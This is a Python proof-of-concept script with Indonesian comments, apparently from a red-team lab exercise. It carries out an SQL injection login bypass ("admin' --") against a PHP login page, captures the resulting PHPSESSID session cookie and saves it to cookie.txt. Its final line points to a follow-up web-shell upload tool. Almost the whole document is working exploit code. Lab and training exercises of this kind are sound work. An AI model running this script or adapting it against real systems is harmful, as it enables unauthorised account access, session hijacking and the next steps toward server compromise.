#!/usr/bin/env python3
"""
╔══════════════════════════════════════════╗
║  TOOL #1: SQLi LOGIN BYPASS             ║
║  Dibuat oleh: Red Team 2 — PoC Developer      ║
║  Dibuat oleh: Red Team 2 (Exploit)       ║
╚══════════════════════════════════════════╝

Fungsi:
  Melakukan SQL Injection login bypass terhadap target v1-vulnerable.
  Menghasilkan session cookie yang bisa dipakai untuk tahap selanjutnya.

Usage:
  python3 sqli_login.py http://127.0.0.1:8000
  python3 sqli_login.py http://127.0.0.1:8000 --payload "dosen' --"

Output:
  - Session cookie (PHPSESSID) ditampilkan
  - Cookie disimpan ke file cookie.txt untuk dipakai tool berikutnya
"""

import sys
import requests
from urllib.parse import urljoin


BANNER = """
  ┌─────────────────────────────────────┐
  │  🔓 SQLi LOGIN BYPASS — Red Team 2       │
  │  Target: v1-vulnerable login.php    │
  └─────────────────────────────────────┘
"""


def main():
    if len(sys.argv) < 2:
        print("Usage: python3 sqli_login.py <TARGET_URL> [--payload PAYLOAD]")
        print("Contoh: python3 sqli_login.py http://127.0.0.1:8000")
        print("        python3 sqli_login.py http://127.0.0.1:8000 --payload \"admin' --\"")
        sys.exit(1)

    base_url = sys.argv[1].rstrip("/")

    # Parse optional payload
    sqli_payload = "admin' --"
    if "--payload" in sys.argv:
        idx = sys.argv.index("--payload")
        if idx + 1 < len(sys.argv):
            sqli_payload = sys.argv[idx + 1]

    print(BANNER)
    print(f"[*] Target: {base_url}/login.php")
    print(f"[*] Payload: username={sqli_payload}")

    login_url = urljoin(base_url, "/login.php")
    sess = requests.Session()

    try:
        resp = sess.post(
            login_url,
            data={"username": sqli_payload, "password": "x"},
            timeout=10,
            allow_redirects=False,
        )
    except requests.RequestException as e:
        print(f"[-] Gagal koneksi: {e}")
        sys.exit(1)

    print(f"[*] HTTP Status: {resp.status_code}")

    # Cek apakah berhasil
    cookies = sess.cookies.get_dict()
    phpsessid = cookies.get("PHPSESSID", "")

    if resp.status_code == 302 and "dashboard.php" in resp.headers.get("Location", ""):
        print(f"[+] BYPASS BERHASIL! Redirect ke dashboard.php")
        print(f"[+] PHPSESSID: {phpsessid}")

        # Simpan cookie ke file
        with open("cookie.txt", "w") as f:
            f.write(phpsessid)
        print(f"[+] Cookie disimpan ke cookie.txt")

    elif phpsessid:
        # Coba verifikasi dengan akses dashboard
        dashboard_url = urljoin(base_url, "/dashboard.php")
        dash_resp = sess.get(dashboard_url, timeout=10)
        if "Panel Redaksi" in dash_resp.text or dash_resp.status_code == 200:
            print(f"[+] BYPASS BERHASIL! Session valid.")
            print(f"[+] PHPSESSID: {phpsessid}")
            with open("cookie.txt", "w") as f:
                f.write(phpsessid)
            print(f"[+] Cookie disimpan ke cookie.txt")
        else:
            print(f"[-] Session tidak bisa akses dashboard.")
            sys.exit(1)
    else:
        print(f"[-] BYPASS GAGAL — target mungkin sudah di-hardening.")
        print(f"    Response headers: {dict(resp.headers)}")
        sys.exit(1)

    print(f"\n[*] Tool berikutnya: python3 upload_webshell.py {base_url}")


if __name__ == "__main__":
    main()
